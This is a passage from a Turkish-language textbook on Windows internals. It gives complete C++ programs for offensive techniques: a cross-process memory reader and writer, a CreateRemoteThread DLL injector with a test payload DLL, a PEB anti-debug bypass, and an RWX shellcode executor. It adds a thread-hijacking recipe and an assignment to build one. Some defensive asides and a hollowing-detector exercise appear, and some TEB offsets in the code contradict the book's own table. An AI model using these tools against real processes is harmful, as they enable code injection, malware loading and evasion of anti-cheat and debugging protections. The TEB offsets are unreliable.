// Bu, Cheat Engine'in "First Scan" özelliğinin basitleştirilmiş hali
std::vector<uintptr_t> ScanMemoryForValue(HANDLE hProcess, int targetValue) {
    std::vector<uintptr_t> results;
    
    SYSTEM_INFO si{};
    GetSystemInfo(&si);
    
    uintptr_t addr = reinterpret_cast<uintptr_t>(si.lpMinimumApplicationAddress);
    uintptr_t maxAddr = reinterpret_cast<uintptr_t>(si.lpMaximumApplicationAddress);
    
    MEMORY_BASIC_INFORMATION mbi{};
    
    while (addr < maxAddr) {
        if (VirtualQueryEx(hProcess, reinterpret_cast<LPCVOID>(addr), 
                           &mbi, sizeof(mbi)) == 0) {
            addr += 4096;
            continue;
        }
        
        // Sadece commit edilmiş, okunabilir ve yazılabilir belleği tara
        if (mbi.State == MEM_COMMIT && 
            (mbi.Protect == PAGE_READWRITE || 
             mbi.Protect == PAGE_EXECUTE_READWRITE ||
             mbi.Protect == PAGE_WRITECOPY)) {
            
            std::vector<uint8_t> buffer(mbi.RegionSize);
            SIZE_T bytesRead = 0;
            
            if (ReadProcessMemory(hProcess, mbi.BaseAddress, 
                                   buffer.data(), mbi.RegionSize, &bytesRead)) {
                // Buffer içinde targetValue'yu ara (4-byte int olarak)
                for (size_t i = 0; i + sizeof(int) <= bytesRead; i += sizeof(int)) {
                    int value = *reinterpret_cast<int*>(&buffer[i]);
                    if (value == targetValue) {
                        results.push_back(
                            reinterpret_cast<uintptr_t>(mbi.BaseAddress) + i
                        );
                    }
                }
            }
        }
        
        addr = reinterpret_cast<uintptr_t>(mbi.BaseAddress) + mbi.RegionSize;
    }
    
    return results;
}

// ── Belirli bir adresteki değeri değiştir ──
bool WriteValue(HANDLE hProcess, uintptr_t address, int newValue) {
    SIZE_T written = 0;
    DWORD oldProtect = 0;
    
    // Önce sayfanın yazma iznini aç (gerekirse)
    VirtualProtectEx(hProcess, reinterpret_cast<LPVOID>(address), 
                     sizeof(int), PAGE_READWRITE, &oldProtect);
    
    BOOL success = WriteProcessMemory(
        hProcess, 
        reinterpret_cast<LPVOID>(address),
        &newValue, 
        sizeof(int), 
        &written
    );
    
    // Eski korumayı geri yükle
    VirtualProtectEx(hProcess, reinterpret_cast<LPVOID>(address), 
                     sizeof(int), oldProtect, &oldProtect);
    
    return success && written == sizeof(int);
}

int main() {
    std::cout << "=== Cross-Process Memory Manipulator ===" << std::endl;
    std::cout << "(Yonetici olarak calistirilmali!)\n" << std::endl;
    
    // ── Hedef process ──
    std::cout << "Hedef process adi (orn: notepad.exe): ";
    std::wstring targetName;
    std::wcin >> targetName;
    
    DWORD pid = FindProcessByName(targetName.c_str());
    if (pid == 0) {
        std::cout << "Process bulunamadi!" << std::endl;
        return 1;
    }
    std::cout << "[+] PID: " << pid << std::endl;
    
    // PROCESS_ALL_ACCESS: okuma, yazma, thread oluşturma, bilgi sorgulama
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) {
        std::cout << "OpenProcess basarisiz. Yonetici olarak calistirin!" << std::endl;
        return 1;
    }
    std::cout << "[+] Process acildi. Handle: 0x" 
              << std::hex << hProcess << std::endl;
    
    // ── Menü döngüsü ──
    while (true) {
        std::cout << std::dec << "\n--- Menu ---" << std::endl;
        std::cout << "1. Bellekte deger ara (int)" << std::endl;
        std::cout << "2. Adresteki degeri oku" << std::endl;
        std::cout << "3. Adresteki degeri degistir" << std::endl;
        std::cout << "4. Bellek haritasini goster" << std::endl;
        std::cout << "5. Cikis" << std::endl;
        std::cout << "Secim: ";
        
        int choice;
        std::cin >> choice;
        
        if (choice == 1) {
            std::cout << "Aranacak deger (int): ";
            int target;
            std::cin >> target;
            
            std::cout << "[*] Taranıyor..." << std::endl;
            auto results = ScanMemoryForValue(hProcess, target);
            
            std::cout << "[+] " << results.size() << " sonuc bulundu." << std::endl;
            int showCount = min(static_cast<int>(results.size()), 20);
            for (int i = 0; i < showCount; i++) {
                std::cout << "  [" << i << "] 0x" << std::hex << results[i] << std::endl;
            }
            if (results.size() > 20) {
                std::cout << "  ... ve " << std::dec 
                          << (results.size() - 20) << " tane daha" << std::endl;
            }
        }
        else if (choice == 2) {
            std::cout << "Adres (hex, orn: 7FF6A3B40000): ";
            uintptr_t addr;
            std::cin >> std::hex >> addr;
            
            int value = 0;
            SIZE_T read = 0;
            if (ReadProcessMemory(hProcess, reinterpret_cast<LPCVOID>(addr), 
                                   &value, sizeof(value), &read)) {
                std::cout << "[+] 0x" << std::hex << addr 
                          << " = " << std::dec << value 
                          << " (0x" << std::hex << value << ")" << std::endl;
            } else {
                std::cout << "[-] Okuma basarisiz!" << std::endl;
            }
        }
        else if (choice == 3) {
            std::cout << "Adres (hex): ";
            uintptr_t addr;
            std::cin >> std::hex >> addr;
            std::cout << "Yeni deger (int): ";
            int newVal;
            std::cin >> std::dec >> newVal;
            
            if (WriteValue(hProcess, addr, newVal)) {
                std::cout << "[+] Yazma basarili: 0x" << std::hex << addr 
                          << " = " << std::dec << newVal << std::endl;
            } else {
                std::cout << "[-] Yazma basarisiz!" << std::endl;
            }
        }
        else if (choice == 4) {
            // Bellek haritasını göster
            MEMORY_BASIC_INFORMATION mbi{};
            uintptr_t addr = 0;
            
            std::cout << std::left 
                      << std::setw(18) << "ADRES" 
                      << std::setw(12) << "BOYUT"
                      << std::setw(8) << "DURUM"
                      << std::setw(8) << "KORUMA"
                      << "TIP" << std::endl;
            std::cout << std::string(60, '-') << std::endl;
            
            int regionCount = 0;
            while (VirtualQueryEx(hProcess, reinterpret_cast<LPCVOID>(addr), 
                                  &mbi, sizeof(mbi)) && regionCount < 30) {
                if (mbi.State == MEM_COMMIT) {
                    const char* state = "COMMIT";
                    const char* type = "???";
                    if (mbi.Type == MEM_IMAGE) type = "IMAGE";
                    else if (mbi.Type == MEM_MAPPED) type = "MAPPED";
                    else if (mbi.Type == MEM_PRIVATE) type = "PRIVATE";
                    
                    std::string prot;
                    if (mbi.Protect & PAGE_EXECUTE_READWRITE) prot = "RWX";
                    else if (mbi.Protect & PAGE_EXECUTE_READ) prot = "RX";
                    else if (mbi.Protect & PAGE_READWRITE) prot = "RW";
                    else if (mbi.Protect & PAGE_READONLY) prot = "R";
                    else prot = "?";
                    
                    std::cout << "0x" << std::hex << std::setw(16) 
                              << reinterpret_cast<uintptr_t>(mbi.BaseAddress)
                              << std::dec << std::setw(12) << mbi.RegionSize
                              << std::setw(8) << state
                              << std::setw(8) << prot
                              << type << std::endl;
                    regionCount++;
                }
                addr = reinterpret_cast<uintptr_t>(mbi.BaseAddress) + mbi.RegionSize;
            }
        }
        else {
            break;
        }
    }
    
    CloseHandle(hProcess);
    return 0;
}
```

---

## 12.5 — 🏭 Proje: DLL Injector — Başka Process'e Kod Enjekte Et

Bu kitabın en kritik projelerinden biri. **Başka bir process'in adres uzayına** kendi DLL'imizi yüklüyoruz. Game modding, security research ve kötü amaçlı yazılımların temel tekniği budur.

Teknik: `CreateRemoteThread` + `LoadLibraryA`

```cpp
// dll_injector.cpp
// Derleme: cl /EHsc /W4 /std:c++17 dll_injector.cpp
// Kullanım: dll_injector.exe <PID> <DLL_tam_yolu>
// Örnek: dll_injector.exe 1234 C:\test\payload.dll
//
// ⚠ YÖNETİCİ OLARAK ÇALIŞTIRIN
// ⚠ Bu kodu sadece kendi yazılımlarınızda ve test ortamlarında kullanın

#include <Windows.h>
#include <iostream>
#include <string>

int main(int argc, char* argv[]) {
    if (argc < 3) {
        std::cout << "Kullanim: " << argv[0] << " <PID> <DLL_yolu>" << std::endl;
        std::cout << "Ornek  : " << argv[0] 
                  << " 1234 C:\\test\\payload.dll" << std::endl;
        return 1;
    }
    
    DWORD targetPid = std::stoul(argv[1]);
    std::string dllPath = argv[2];
    
    std::cout << "=== DLL Injector ===" << std::endl;
    std::cout << "Hedef PID : " << targetPid << std::endl;
    std::cout << "DLL Yolu  : " << dllPath << std::endl;
    
    // ── Adım 1: Hedef process'i aç ──
    // PROCESS_CREATE_THREAD: CreateRemoteThread için
    // PROCESS_VM_OPERATION: VirtualAllocEx için
    // PROCESS_VM_WRITE: WriteProcessMemory için
    HANDLE hProcess = OpenProcess(
        PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | 
        PROCESS_VM_WRITE | PROCESS_QUERY_INFORMATION,
        FALSE, targetPid
    );
    
    if (!hProcess) {
        std::cerr << "[-] OpenProcess basarisiz! Hata: " 
                  << GetLastError() << std::endl;
        std::cerr << "    Yonetici olarak calistirin." << std::endl;
        return 1;
    }
    std::cout << "[+] Process acildi." << std::endl;
    
    // ── Adım 2: Hedef process'te bellek ayır ──
    // DLL yolunu yazacağımız bir alan lazım.
    // VirtualAllocEx: BAŞKA process'in adres uzayında bellek ayırır
    size_t pathSize = dllPath.size() + 1; // null terminator dahil
    
    LPVOID remoteMem = VirtualAllocEx(
        hProcess,           // Hedef process
        nullptr,            // Adres önerisi yok, OS seçsin
        pathSize,           // Ayrılacak boyut
        MEM_COMMIT | MEM_RESERVE,  // Commit + reserve
        PAGE_READWRITE      // Okuma + yazma izni
    );
    
    if (!remoteMem) {
        std::cerr << "[-] VirtualAllocEx basarisiz!" << std::endl;
        CloseHandle(hProcess);
        return 1;
    }
    std::cout << "[+] Hedef process'te bellek ayrildi: 0x" 
              << std::hex << remoteMem << std::endl;
    
    // ── Adım 3: DLL yolunu hedef process'in belleğine yaz ──
    SIZE_T written = 0;
    BOOL writeOk = WriteProcessMemory(
        hProcess,           // Hedef process
        remoteMem,          // Hedef adres (az önce ayırdığımız)
        dllPath.c_str(),    // Kaynak veri (DLL yolu string'i)
        pathSize,           // Yazılacak byte sayısı
        &written            // Gerçekte yazılan byte sayısı
    );
    
    if (!writeOk || written != pathSize) {
        std::cerr << "[-] WriteProcessMemory basarisiz!" << std::endl;
        VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }
    std::cout << "[+] DLL yolu hedefe yazildi (" << written << " byte)" << std::endl;
    
    // ── Adım 4: LoadLibraryA'nın adresini bul ──
    // LoadLibraryA kernel32.dll'de.
    // kernel32.dll tüm process'lerde AYNI adrese yüklenir (ASLR aynı session'da
    // aynı adresi verir), bu yüzden bizim process'teki adresi hedefte de geçerli.
    FARPROC pLoadLibrary = GetProcAddress(
        GetModuleHandleA("kernel32.dll"), "LoadLibraryA"
    );
    
    if (!pLoadLibrary) {
        std::cerr << "[-] LoadLibraryA adresi bulunamadi!" << std::endl;
        VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }
    std::cout << "[+] LoadLibraryA adresi: 0x" 
              << std::hex << pLoadLibrary << std::endl;
    
    // ── Adım 5: Hedef process'te yeni thread oluştur ──
    // Bu thread, LoadLibraryA(remoteMem) çağırır.
    // remoteMem → hedef process'te DLL yolu string'inin adresi
    // LoadLibraryA tek parametre alır (LPCSTR) → bu parametre remoteMem
    HANDLE hThread = CreateRemoteThread(
        hProcess,                                    // Hedef process
        nullptr,                                     // Güvenlik öznitelikleri (varsayılan)
        0,                                           // Stack boyutu (varsayılan)
        reinterpret_cast<LPTHREAD_START_ROUTINE>(pLoadLibrary), // Thread fonksiyonu
        remoteMem,                                   // Fonksiyon parametresi
        0,                                           // Hemen çalıştır
        nullptr                                      // Thread ID (ihtiyacımız yok)
    );
    
    if (!hThread) {
        std::cerr << "[-] CreateRemoteThread basarisiz! Hata: " 
                  << GetLastError() << std::endl;
        VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }
    
    std::cout << "[+] Remote thread olusturuldu!" << std::endl;
    
    // ── Adım 6: Thread'in bitmesini bekle ──
    WaitForSingleObject(hThread, 5000); // 5 saniye timeout
    
    // Thread'in dönüş değerini al (LoadLibrary'nin döndürdüğü HMODULE)
    DWORD exitCode = 0;
    GetExitCodeThread(hThread, &exitCode);
    
    if (exitCode != 0) {
        std::cout << "[+] BASARILI! DLL yuklendi. HMODULE: 0x" 
                  << std::hex << exitCode << std::endl;
    } else {
        std::cout << "[-] DLL yuklenemedi (LoadLibrary NULL dondurdu)." << std::endl;
        std::cout << "    DLL yolunu kontrol edin: " << dllPath << std::endl;
    }
    
    // ── Temizlik ──
    VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE);
    CloseHandle(hThread);
    CloseHandle(hProcess);
    
    return 0;
}
```

**Test için basit bir payload DLL:**

```cpp
// payload.dll — Test amaçlı DLL
// Derleme: cl /LD /EHsc payload.cpp
// Çıktı: payload.dll

#include <Windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        // Enjeksiyon başarılı olduğunda bu çalışır
        MessageBoxA(nullptr, 
                    "DLL basariyla enjekte edildi!\nBu mesaj hedef process icinden geliyor.",
                    "Injection Basarili", 
                    MB_OK | MB_ICONWARNING);
    }
    return TRUE;
}
```

---

## 12.6 — 🏭 Proje: Anti-Debug Bypass — PEB Manipülasyonu

Birçok yazılım (özellikle anti-cheat ve DRM) `PEB.BeingDebugged` bayrağını kontrol ederek debugger tespiti yapar. Bu proje, hedef process'in PEB'ini değiştirerek **debugger tespitini atlatır** — aynı zamanda savunma tarafı olarak bu tekniği bilmen gerekir:

```cpp
// peb_patcher.cpp
// Derleme: cl /EHsc /W4 peb_patcher.cpp
// Kullanım: peb_patcher.exe <PID>
//
// Hedef process'in PEB'indeki anti-debug bayraklarını temizler.
// Savunma perspektifi: Anti-cheat bu bayrakları periyodik kontrol etmeli,
// tek seferlik kontrol yeterli DEĞİLDİR.

#include <Windows.h>
#include <winternl.h>
#include <iostream>

// NtQueryInformationProcess typedef
typedef NTSTATUS(NTAPI* NtQueryInformationProcess_t)(
    HANDLE ProcessHandle,
    PROCESSINFOCLASS ProcessInformationClass,
    PVOID ProcessInformation,
    ULONG ProcessInformationLength,
    PULONG ReturnLength
);

int main(int argc, char* argv[]) {
    if (argc < 2) {
        std::cout << "Kullanim: " << argv[0] << " <PID>" << std::endl;
        return 1;
    }
    
    DWORD pid = std::stoul(argv[1]);
    std::cout << "=== PEB Anti-Debug Bypass ===" << std::endl;
    std::cout << "Hedef PID: " << pid << std::endl;
    
    // ntdll'den NtQueryInformationProcess'i al
    auto NtQueryInformationProcess = reinterpret_cast<NtQueryInformationProcess_t>(
        GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryInformationProcess")
    );
    
    HANDLE hProcess = OpenProcess(
        PROCESS_QUERY_INFORMATION | PROCESS_VM_READ | PROCESS_VM_WRITE | 
        PROCESS_VM_OPERATION, FALSE, pid
    );
    
    if (!hProcess) {
        std::cerr << "[-] OpenProcess basarisiz!" << std::endl;
        return 1;
    }
    
    // ── PEB adresini bul ──
    PROCESS_BASIC_INFORMATION pbi{};
    ULONG retLen = 0;
    
    NTSTATUS status = NtQueryInformationProcess(
        hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen
    );
    
    if (status != 0) {
        std::cerr << "[-] NtQueryInformationProcess basarisiz: 0x" 
                  << std::hex << status << std::endl;
        CloseHandle(hProcess);
        return 1;
    }
    
    std::cout << "[+] PEB Adresi: 0x" << std::hex << pbi.PebBaseAddress << std::endl;
    
    // ── PEB.BeingDebugged okuma (offset +0x002) ──
    uintptr_t pebAddr = reinterpret_cast<uintptr_t>(pbi.PebBaseAddress);
    BYTE beingDebugged = 0;
    SIZE_T bytesRead = 0;
    
    ReadProcessMemory(hProcess, 
                       reinterpret_cast<LPCVOID>(pebAddr + 0x002),
                       &beingDebugged, 1, &bytesRead);
    
    std::cout << "[*] PEB.BeingDebugged (onceki): " 
              << static_cast<int>(beingDebugged) << std::endl;
    
    // ── BeingDebugged'ı sıfırla ──
    BYTE zero = 0;
    SIZE_T bytesWritten = 0;
    WriteProcessMemory(hProcess,
                        reinterpret_cast<LPVOID>(pebAddr + 0x002),
                        &zero, 1, &bytesWritten);
    
    // Doğrula
    ReadProcessMemory(hProcess,
                       reinterpret_cast<LPCVOID>(pebAddr + 0x002),
                       &beingDebugged, 1, &bytesRead);
    
    std::cout << "[+] PEB.BeingDebugged (sonraki): " 
              << static_cast<int>(beingDebugged) << std::endl;
    
    // ── NtGlobalFlag temizle (offset +0x0BC, x64) ──
    // NtGlobalFlag debug altında çalışırken 0x70 olur:
    // FLG_HEAP_ENABLE_TAIL_CHECK (0x10) |
    // FLG_HEAP_ENABLE_FREE_CHECK (0x20) | 
    // FLG_HEAP_VALIDATE_PARAMETERS (0x40)
    DWORD ntGlobalFlag = 0;
    ReadProcessMemory(hProcess,
                       reinterpret_cast<LPCVOID>(pebAddr + 0x0BC),
                       &ntGlobalFlag, sizeof(ntGlobalFlag), &bytesRead);
    
    std::cout << "[*] NtGlobalFlag (onceki): 0x" 
              << std::hex << ntGlobalFlag << std::endl;
    
    DWORD zeroFlag = 0;
    WriteProcessMemory(hProcess,
                        reinterpret_cast<LPVOID>(pebAddr + 0x0BC),
                        &zeroFlag, sizeof(zeroFlag), &bytesWritten);
    
    std::cout << "[+] NtGlobalFlag temizlendi." << std::endl;
    std::cout << "\n[TAMAM] Anti-debug bayraklari temizlendi." << std::endl;
    std::cout << "[NOT] Savunma icin: Bu bayraklari periyodik kontrol edin, "
              << "tek sefer yeterli degil!" << std::endl;
    
    CloseHandle(hProcess);
    return 0;
}
```

---

## 12.7 — 🏭 Proje: Shellcode Executor — Belleğe Kod Yaz ve Çalıştır

Bu proje, ham makine kodunu (shellcode) belleğe yazar ve çalıştırır. Exploitation ve red-team araçlarının temel yapı taşıdır:

```cpp
// shellcode_exec.cpp
// Derleme: cl /EHsc /W4 shellcode_exec.cpp
//
// Kendi process'imizde bellek ayır → shellcode yaz → çalıştır.
// Bu teknik exploit development'ın temel adımıdır.

#include <Windows.h>
#include <iostream>
#include <cstring>

int main() {
    std::cout << "=== Shellcode Executor ===" << std::endl;
    
    // Basit shellcode: MessageBoxA çağırır
    // Bu shellcode x64 Windows için, "Hello from shellcode!" mesajı gösterir.
    // NOT: Gerçek shellcode üretmek için msfvenom veya kendi assembler'ınızı kullanın.
    // Burada basitlik için WinExec("calc.exe", 1) çağıran bir shellcode kullanıyoruz.
    
    // Aslında daha basit bir demo yapalım: doğrudan fonksiyon pointer ile çalıştırma
    // Bu, VirtualAlloc → memcpy → çalıştırma akışını gösterir.
    
    // Basit x64 shellcode: ret (sadece geri dön, hiçbir şey yapma)
    // Gerçek senaryoda buraya msfvenom çıktısı veya kendi shellcode'unuz gelir
    unsigned char shellcode[] = {
        0x48, 0x31, 0xC0,   // xor rax, rax    → RAX = 0
        0x48, 0x83, 0xC0, 0x2A, // add rax, 42 → RAX = 42
        0xC3                // ret             → return 42
    };
    
    std::cout << "[*] Shellcode boyutu: " << sizeof(shellcode) << " byte" << std::endl;
    
    // ── Adım 1: Çalıştırılabilir bellek ayır ──
    // PAGE_EXECUTE_READWRITE: Hem yazılabilir hem çalıştırılabilir
    // Normalde güvenlik riski! Ama shellcode çalıştırmak için zorunlu.
    LPVOID execMem = VirtualAlloc(
        nullptr,              // Adres önerisi yok
        sizeof(shellcode),    // Boyut
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE // RWX — hem yazacağız hem çalıştıracağız
    );
    
    if (!execMem) {
        std::cerr << "[-] VirtualAlloc basarisiz!" << std::endl;
        return 1;
    }
    std::cout << "[+] RWX bellek ayrildi: 0x" << std::hex << execMem << std::endl;
    
    // ── Adım 2: Shellcode'u belleğe kopyala ──
    memcpy(execMem, shellcode, sizeof(shellcode));
    std::cout << "[+] Shellcode bellege kopyalandi." << std::endl;
    
    // ── Adım 3: Çalıştır ──
    // Fonksiyon pointer'a cast et ve çağır
    // Shellcode'umuz RAX'ta 42 döndürüyor
    using ShellcodeFunc = int(*)();
    auto func = reinterpret_cast<ShellcodeFunc>(execMem);
    
    std::cout << "[*] Shellcode calistiriliyor..." << std::endl;
    int result = func();
    std::cout << "[+] Shellcode donusu: " << std::dec << result 
              << " (beklenen: 42)" << std::endl;
    
    // ── Daha güvenli yol: W^X (Write XOR Execute) ──
    // Önce yazılabilir olarak ayır, yaz, sonra çalıştırılabilire çevir
    std::cout << "\n--- Guvenli Yontem (W^X) ---" << std::endl;
    
    LPVOID safeMem = VirtualAlloc(nullptr, sizeof(shellcode),
                                   MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    memcpy(safeMem, shellcode, sizeof(shellcode));
    std::cout << "[+] Shellcode PAGE_READWRITE'a yazildi." << std::endl;
    
    // Şimdi izni RX'e çevir (artık yazılamaz ama çalıştırılabilir)
    DWORD oldProt;
    VirtualProtect(safeMem, sizeof(shellcode), PAGE_EXECUTE_READ, &oldProt);
    std::cout << "[+] Izin PAGE_EXECUTE_READ'e cevirildi (W^X uygulandı)." << std::endl;
    
    result = reinterpret_cast<ShellcodeFunc>(safeMem)();
    std::cout << "[+] Shellcode donusu: " << result << std::endl;
    
    // Temizlik
    VirtualFree(execMem, 0, MEM_RELEASE);
    VirtualFree(safeMem, 0, MEM_RELEASE);
    
    return 0;
}
```

## 12.8 — TEB (Thread Environment Block) ve Thread Manipülasyonu

### 🔬 Teknik Derinlik

Her thread'in kendi TEB'i vardır. `gs:[0x30]` (x64) ile erişilir.

```
TEB Kritik Alanları (x64):
┌──────────────────────────────────────────────────────────────┐
│ Offset   Alan                    Açıklama                    │
├──────────────────────────────────────────────────────────────┤
│ +0x000   NtTib.ExceptionList     SEH zinciri başı (x86)     │
│ +0x008   NtTib.StackBase         Stack'in tabanı (yüksek)   │
│ +0x010   NtTib.StackLimit        Stack'in sınırı (düşük)    │
│ +0x030   NtTib.Self              TEB'in kendi adresi (gs:[0x30]) │
│ +0x048   ProcessEnvironmentBlock PEB pointer (→ process bilgisi) │
│ +0x068   LastErrorValue          GetLastError() değeri       │
│ +0x078   CountOfOwnedCriticalSections  CriticalSection sayacı │
│ +0x1250  ThreadLocalStoragePointer  TLS dizi pointer        │
└──────────────────────────────────────────────────────────────┘
```

### 📌 Mini Örnek: TEB Explorer ve Thread Context Manipülasyonu

```cpp
// teb_explorer.cpp
// Derleme: cl /EHsc /W4 /std:c++17 teb_explorer.cpp

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <cstdint>
#include <intrin.h>
#include <vector>

struct ThreadInfo {
    DWORD  tid;
    void*  tebAddress;
    void*  stackBase;
    void*  stackLimit;
    void*  entryPoint;
    int    priority;
    DWORD  state; // 0=running, 5=waiting, etc.
};

// TEB'i oku (mevcut thread için)
void ExploreCurrentTEB() {
    std::cout << "\n-- Mevcut Thread TEB --" << std::endl;
    
    // gs:[0x30] = TEB adresi (x64)
    auto* teb = reinterpret_cast<uint8_t*>(__readgsqword(0x30));
    
    std::cout << "  TEB adresi     : 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(teb) << std::endl;
    
    // Stack bilgisi
    auto stackBase  = *reinterpret_cast<uintptr_t*>(teb + 0x008);
    auto stackLimit = *reinterpret_cast<uintptr_t*>(teb + 0x010);
    
    std::cout << "  Stack base     : 0x" << stackBase << std::endl;
    std::cout << "  Stack limit    : 0x" << stackLimit << std::endl;
    std::cout << "  Stack boyutu   : " << std::dec 
              << (stackBase - stackLimit) / 1024 << " KB" << std::endl;
    
    // PEB pointer
    auto peb = *reinterpret_cast<uintptr_t*>(teb + 0x060);
    std::cout << "  PEB adresi     : 0x" << std::hex << peb << std::endl;
    
    // LastError
    auto lastErr = *reinterpret_cast<uint32_t*>(teb + 0x068);
    std::cout << "  LastErrorValue : " << std::dec << lastErr << std::endl;
    
    // TID (ClientId.UniqueThread)
    auto tid = *reinterpret_cast<uintptr_t*>(teb + 0x048);
    std::cout << "  Thread ID (CID): " << tid << std::endl;
    
    std::cout << std::dec;
}

// Hedef process'in thread'lerini listele
void EnumerateThreads(DWORD pid) {
    std::cout << "\n-- PID " << pid << " Thread Listesi --" << std::endl;
    
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return;
    
    THREADENTRY32 te = {};
    te.dwSize = sizeof(te);
    
    int count = 0;
    if (Thread32First(hSnap, &te)) {
        do {
            if (te.th32OwnerProcessID == pid) {
                count++;
                
                // Thread handle aç
                HANDLE hThread = OpenThread(
                    THREAD_QUERY_INFORMATION | THREAD_GET_CONTEXT, 
                    FALSE, te.th32ThreadID);
                
                std::cout << "  [" << count << "] TID=" << te.th32ThreadID
                          << " Priority=" << te.tpBasePri;
                
                if (hThread) {
                    // Thread context oku
                    CONTEXT ctx = {};
                    ctx.ContextFlags = CONTEXT_CONTROL | CONTEXT_INTEGER;
                    
                    // Not: kendi thread'imizi SuspendThread yapmadan
                    // GetThreadContext çağıramayız, sonuç güvenilmez olur.
                    // Sadece bilgi amaçlı gösteriyoruz.
                    
                    CloseHandle(hThread);
                }
                std::cout << std::endl;
            }
        } while (Thread32Next(hSnap, &te));
    }
    
    std::cout << "  Toplam: " << count << " thread" << std::endl;
    CloseHandle(hSnap);
}

// Thread Context yapısı açıklama
void ExplainContext() {
    std::cout << "\n-- CONTEXT Struct (x64) --" << std::endl;
    std::cout << R"(
  CONTEXT yapisi, bir thread'in TUM CPU durumunu icerir:

  ContextFlags = CONTEXT_CONTROL:
    RIP    — Instruction pointer (thread nerede calisiyor)
    RSP    — Stack pointer
    RBP    — Frame pointer
    EFLAGS — CPU bayraklari
    CS/SS  — Segment register'lari

  ContextFlags = CONTEXT_INTEGER:
    RAX, RBX, RCX, RDX, RSI, RDI, R8-R15

  ContextFlags = CONTEXT_FLOATING_POINT:
    XMM0-XMM15, MXCSR

  ContextFlags = CONTEXT_DEBUG_REGISTERS:
    DR0-DR3  — Hardware breakpoint adresleri
    DR6      — Debug status
    DR7      — Debug control (breakpoint etkin mi)

  === Thread Hijacking Icin Kullanim ===
  1. SuspendThread(hThread)        — thread duraklat
  2. GetThreadContext(hThread, &ctx) — CPU durumunu oku
  3. ctx.Rip = shellcodeAddr        — RIP'i degistir
  4. SetThreadContext(hThread, &ctx) — yeni durumu yaz
  5. ResumeThread(hThread)          — thread devam et
     → Thread artik senin kodunu calistiriyor!

  [!] EDR Tespiti: NtSuspendThread + NtSetContextThread 
      cagri zinciri izlenir (ETW + kernel callback)
)" << std::endl;
}

int main() {
    std::cout << "=== TEB Explorer & Thread Inspector ===" << std::endl;
    
    ExploreCurrentTEB();
    EnumerateThreads(GetCurrentProcessId());
    ExplainContext();
    
    // Thread Priority demo
    std::cout << "-- Thread Priority --" << std::endl;
    HANDLE hSelf = GetCurrentThread();
    int oldPri = GetThreadPriority(hSelf);
    std::cout << "  Mevcut priority: " << oldPri << std::endl;
    
    SetThreadPriority(hSelf, THREAD_PRIORITY_HIGHEST);
    std::cout << "  Yeni priority  : " << GetThreadPriority(hSelf) << std::endl;
    SetThreadPriority(hSelf, oldPri); // Geri al
    
    return 0;
}
```

> [!CAUTION] **UB Tehlikesi: Dangling Pointer After Thread Termination**
> Bir thread sonlandıktan sonra o thread'in TEB'ine veya stack'ine erişmek Undefined Behavior'dur. Thread handle'ı açık olsa bile TEB/stack serbest bırakılmış olabilir.

---

## 12.9 — Bölüm Özeti

| Proje | Teknik | Agresiflik |
|-------|--------|-----------|
| `peb_module_walker.cpp` | PEB'den API'siz modül listeleme | Evasion — API hook'larını atlatır |
| `memory_manipulator.cpp` | Cross-process memory R/W + scanner | Aktif — başka process'in belleğini okur/yazar |
| `dll_injector.cpp` | CreateRemoteThread + LoadLibrary injection | Agresif — başka process'e kod enjekte eder |
| `peb_patcher.cpp` | PEB.BeingDebugged + NtGlobalFlag temizleme | Agresif — anti-debug bypass |
| `shellcode_exec.cpp` | VirtualAlloc(RWX) + shellcode execution | Agresif — ham makine kodu çalıştırma + W^X |
| `teb_explorer.cpp` | TEB okuma + thread listeleme + CONTEXT açıklama | Analiz — thread-level inspection |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Process Hollowing Detector" (Orta-İleri)

Process hollowing, meşru bir process'in (ör: svchost.exe) belleğinin boşaltılıp yerine zararlı kodun yazılması tekniğidir. Bir araç yaz:
- Çalışan tüm process'leri listele
- Her process için: diskteki EXE'nin entry point'i ile bellekteki entry point'i karşılaştır
- Uyuşmazlık varsa → `[HOLLOW!]` olarak işaretle
- İpucu: `ReadProcessMemory` ile bellekteki PE header'ı oku, disktekiyle kıyasla

### Ödev 2: "Thread Hijacker" (İleri)

DLL injection'ın `CreateRemoteThread` kullanmayan alternatifi:
- Hedef process'in mevcut bir thread'ini `SuspendThread` ile duraklat
- `GetThreadContext` ile thread'in register'larını oku
- `RIP`'i kendi shellcode adresinize yönlendir (`SetThreadContext`)
- Shellcode işini bitirince orijinal RIP'e geri dönsün
- `ResumeThread` ile thread'i devam ettir

### Ödev 3: "Full Process Inspector" (Kısım II Ünite Projesi Parçası)

Tek bir araçta birleştir:
1. PEB'den modül listesi (API'siz)
2. Her modülün export sayısı
3. IAT hook tespiti (Bölüm 11'deki kodu entegre et)
4. Process'in bellek haritası (commit/reserve/free bölgeler, izinler)
5. Thread listesi + her thread'in TEB adresi ve stack aralığı
6. Tüm çıktıyı JSON formatında dosyaya kaydet

---

*Sonraki Bölüm: **Bölüm 13 — NTAPI & Undocumented Windows: ntdll.dll, NtQuerySystemInformation, Syscall Numaraları ve Direct Syscall Kavramı***



# BÖLÜM 13: NTAPI & Undocumented Windows — ntdll.dll, Syscall Numaraları ve Direct Syscall

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Windows'un gerçek API'si kernel32.dll değil, ntdll.dll'dir. Microsoft'un belgelemediği fonksiyonlar, işletim sisteminin gerçek gücünü barındırır."*

---

